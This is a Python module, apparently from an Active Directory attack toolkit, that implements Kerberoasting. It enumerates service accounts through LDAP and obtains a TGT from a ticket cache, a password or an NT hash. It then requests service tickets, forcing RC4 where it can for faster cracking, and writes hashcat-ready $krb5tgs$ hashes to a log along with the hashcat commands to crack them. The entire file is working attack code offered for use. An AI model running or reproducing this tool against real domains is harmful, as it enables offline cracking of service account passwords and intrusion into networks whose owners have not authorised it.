# kerberoasting: enumerate accounts with SPNs and request their TGS to print
# crackable hashes (hashcat 13100/19600/19700).
# Hash formatting follows NetExec's kerberos.py and targetedKerberoast.py.
import builtins
import os
import re
from binascii import hexlify, unhexlify
from datetime import datetime

from rich import print

# Kerberos encryption type numbers (RFC 3961 / MS-KILE).
ETYPE_RC4_HMAC = 23
ETYPE_AES128_CTS_HMAC_SHA1_96 = 17
ETYPE_AES256_CTS_HMAC_SHA1_96 = 18
ETYPE_DES_CBC_MD5 = 3

HASHCAT_MODES = {
    ETYPE_RC4_HMAC: 13100,
    ETYPE_AES128_CTS_HMAC_SHA1_96: 19600,
    ETYPE_AES256_CTS_HMAC_SHA1_96: 19700,
}
ETYPE_NAMES = {
    ETYPE_RC4_HMAC: "RC4-HMAC",
    ETYPE_AES128_CTS_HMAC_SHA1_96: "AES128-CTS-HMAC-SHA1-96",
    ETYPE_AES256_CTS_HMAC_SHA1_96: "AES256-CTS-HMAC-SHA1-96",
    ETYPE_DES_CBC_MD5: "DES-CBC-MD5",
}


def format_tgs_hash(username, realm, spn, etype, cipher):
    """Build a hashcat/john-compatible $krb5tgs$ hash from ticket cipher bytes."""
    spn_fmt = spn.replace(":", "~")
    realm = str(realm)

    if etype in (ETYPE_RC4_HMAC, ETYPE_DES_CBC_MD5):
        checksum = hexlify(cipher[:16]).decode()
        data = hexlify(cipher[16:]).decode()
        return f"$krb5tgs${etype}$*{username}${realm}${spn_fmt}*${checksum}${data}"
    if etype in (ETYPE_AES128_CTS_HMAC_SHA1_96, ETYPE_AES256_CTS_HMAC_SHA1_96):
        checksum = hexlify(cipher[-12:]).decode()
        data = hexlify(cipher[:-12]).decode()
        return f"$krb5tgs${etype}${username}${realm}$*{spn_fmt}*${checksum}${data}"
    return None


def get_tgt(session):
    """Return (tgt_data, realm) for the active session.

    Prefers a TGT already present in the ccache (Kerberos sessions) and falls
    back to requesting one with the session password or NT hash (NTLM sessions).
    """
    from impacket.krb5.ccache import CCache
    from impacket.krb5.kerberosv5 import getKerberosTGT
    from impacket.krb5.types import Principal
    from impacket.krb5 import constants

    domain = session.get("domain")
    username = session.get("username")
    dc_ip = session.get("ip")
    realm = (domain or "").upper()

    if not domain or not username or not dc_ip:
        raise Exception("session is missing domain, username, or DC IP")

    # 1) Reuse a TGT from the session's ccache when one exists.
    ccache_path = session.get("ccache") or os.environ.get("KRB5CCNAME")
    if ccache_path and os.path.exists(ccache_path):
        try:
            if ccache_path.lower().endswith(".kirbi"):
                ccache = CCache.loadKirbiFile(ccache_path)
            else:
                try:
                    ccache = CCache.loadFile(ccache_path)
                except Exception:
                    ccache = CCache.loadKirbiFile(ccache_path)
            principal = f"krbtgt/{realm}@{realm}"
            creds = ccache.getCredential(principal, anySPN=False)
            if creds is not None:
                tgt = creds.toTGT()
                print(f"[*] Using TGT from ticket cache ({ccache_path})")
                return tgt, realm
        except Exception as exc:
            print(f"[yellow][!] Could not read TGT from {ccache_path}: {exc}[/yellow]")

    # 2) Request a fresh TGT with the session's credentials.
    password = session.get("password")
    nthash = session.get("nthash") or ""
    lmhash = ""

    if nthash and ":" in nthash:
        lmhash, nthash = nthash.split(":", 1)

    if not nthash and not password:
        raise Exception(
            "no TGT in ticket cache and no password/NT hash in session; "
            "kerberoasting needs a TGT (use connect/connect_hash/connectk/connectk_hash "
            "or a ccache that contains a TGT)"
        )

    client_name = Principal(username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)

    if nthash:
        try:
            nt = unhexlify(nthash)
            lm = unhexlify(lmhash) if lmhash else b""
        except Exception as exc:
            raise Exception(f"invalid NT hash in session: {exc}") from exc
        tgt, cipher, old_session_key, session_key = getKerberosTGT(
            client_name, "", realm, lm, nt, "", dc_ip
        )
    else:
        # Passing the NT hashes derived from the password forces an RC4 TGT
        # (and typically RC4 service tickets, which are faster to crack).
        try:
            from impacket.ntlm import compute_lmhash, compute_nthash
            lm = compute_lmhash(password)
            nt = compute_nthash(password)
            tgt, cipher, old_session_key, session_key = getKerberosTGT(
                client_name, "", realm, lm, nt, "", dc_ip
            )
        except Exception:
            tgt, cipher, old_session_key, session_key = getKerberosTGT(
                client_name, password, realm, b"", b"", "", dc_ip
            )

    print(f"[*] Requested TGT for {username}@{realm} from {dc_ip}")
    return {
        "KDC_REP": tgt,
        "cipher": cipher,
        "sessionKey": session_key,
    }, realm


def request_tgs_hash(session, tgt_data, realm, username, spns, dc_ip):
    """Request a TGS for one account's SPNs and return (hash_line, etype, spn)."""
    from impacket.krb5.kerberosv5 import getKerberosTGS
    from impacket.krb5.types import Principal
    from impacket.krb5 import constants
    from impacket.krb5.asn1 import TGS_REP
    from pyasn1.codec.der import decoder

    def _request(principal, label):
        tgs, cipher, old_session_key, session_key = getKerberosTGS(
            principal,
            realm,
            dc_ip,
            tgt_data["KDC_REP"],
            tgt_data["cipher"],
            tgt_data["sessionKey"],
        )
        decoded = decoder.decode(tgs, asn1Spec=TGS_REP())[0]
        enc = decoded["ticket"]["enc-part"]
        etype = int(enc["etype"])
        cipher_bytes = enc["cipher"].asOctets()
        ticket_realm = str(decoded["ticket"]["realm"])
        hash_line = format_tgs_hash(username, ticket_realm, label, etype, cipher_bytes)
        if hash_line is None:
            raise Exception(f"unsupported ticket etype {etype}")
        return hash_line, etype, label

    last_error = None
    # Classic Kerberoasting: request a TGS for the account's actual SPN(s).
    for spn in spns:
        try:
            server_name = Principal(spn, type=constants.PrincipalNameType.NT_SRV_INST.value)
            return _request(server_name, spn)
        except Exception as exc:
            last_error = exc

    # Fallback used by targetedKerberoast/NetExec: ask for the account using its
    # down-level logon name (NT_MS_PRINCIPAL), which also produces a ticket
    # encrypted with the account's password key.
    try:
        ms_principal = Principal()
        ms_principal.type = constants.PrincipalNameType.NT_MS_PRINCIPAL.value
        ms_principal.components = [f"{realm}\\{username}"]
        return _request(ms_principal, f"{realm}\\{username}")
    except Exception as exc:
        last_error = exc

    if last_error is not None:
        raise last_error
    raise Exception("account has no usable SPN")


def _sanitize_path_component(value):
    return re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", str(value))


def _save_hashes(session, hashes):
    """Save hashes one per line under ./logs; returns the file path."""
    domain = session.get("domain") or "domain"
    log_dir = os.path.join(os.getcwd(), "logs")
    os.makedirs(log_dir, exist_ok=True)
    filename = _sanitize_path_component(
        f"{domain}_kerberoasting_{datetime.now().strftime('%Y-%m-%d_%H%M%S')}.log"
    )
    path = os.path.join(log_dir, filename)
    with open(path, "w", encoding="utf-8") as outfile:
        for _, line in hashes:
            outfile.write(line + "\n")
    return path


def kerberoastable(conn, base_dn, session=None):
    """Enumerate SPN accounts and request/print their TGS hashes by default."""
    search_filter = (
        "(&(objectClass=user)(!(objectClass=computer))"
        "(servicePrincipalName=*)(!(sAMAccountName=krbtgt)))"
    )
    conn.search(base_dn, search_filter, attributes=["sAMAccountName", "servicePrincipalName"])
    print("\n[bold red]Kerberoastable Accounts[/bold red]")

    accounts = []
    for entry in conn.entries:
        user = str(entry.sAMAccountName)
        spns = []
        if "servicePrincipalName" in entry:
            attr = entry["servicePrincipalName"]
            values = getattr(attr, "values", None) or []
            spns = [str(s) for s in values if str(s)]
        if not spns:
            spns = [p.strip(" '") for p in str(entry.servicePrincipalName).strip("[]'\"").split(",") if p.strip(" '")]

        print(f"[bold red] {user} - {', '.join(spns)}[/bold red]")
        accounts.append((user, spns))

    if not accounts:
        print("[yellow][!] No kerberoastable accounts found.[/yellow]")
        return []

    if session is None:
        print("[yellow][!] No active session credentials available to request TGS hashes.[/yellow]")
        return []

    try:
        tgt_data, realm = get_tgt(session)
    except Exception as exc:
        print(f"[bold red][-] Could not obtain a TGT for kerberoasting: {exc}[/bold red]")
        return []

    dc_ip = session.get("ip")
    hashes = []
    etypes_seen = set()
    print("\n[bold cyan]Requesting TGS hashes...[/bold cyan]")

    for user, spns in accounts:
        try:
            hash_line, etype, spn = request_tgs_hash(session, tgt_data, realm, user, spns, dc_ip)
        except Exception as exc:
            print(f"[bold red][-] {user}: failed to request TGS hash: {exc}[/bold red]")
            continue

        etype_name = ETYPE_NAMES.get(etype, f"etype {etype}")
        print(f"[bold green][+] {user} ({etype_name}, SPN: {spn})[/bold green]")
        builtins.print(hash_line)
        hashes.append((user, hash_line))
        etypes_seen.add(etype)

    if not hashes:
        print("[bold yellow][!] No TGS hashes obtained.[/bold yellow]")
        return []

    try:
        path = _save_hashes(session, hashes)
    except OSError as exc:
        print(f"[bold red][-] Could not save hashes: {exc}[/bold red]")
    else:
        print(f"[bold green][+] Saved {len(hashes)} kerberoast hash(es) to {path}[/bold green]")
        modes = sorted({HASHCAT_MODES[etype] for etype in etypes_seen if etype in HASHCAT_MODES})
        for mode in modes:
            print(f"[*] Crack with: hashcat -m {mode} \"{path}\" <wordlist>")

    return hashes
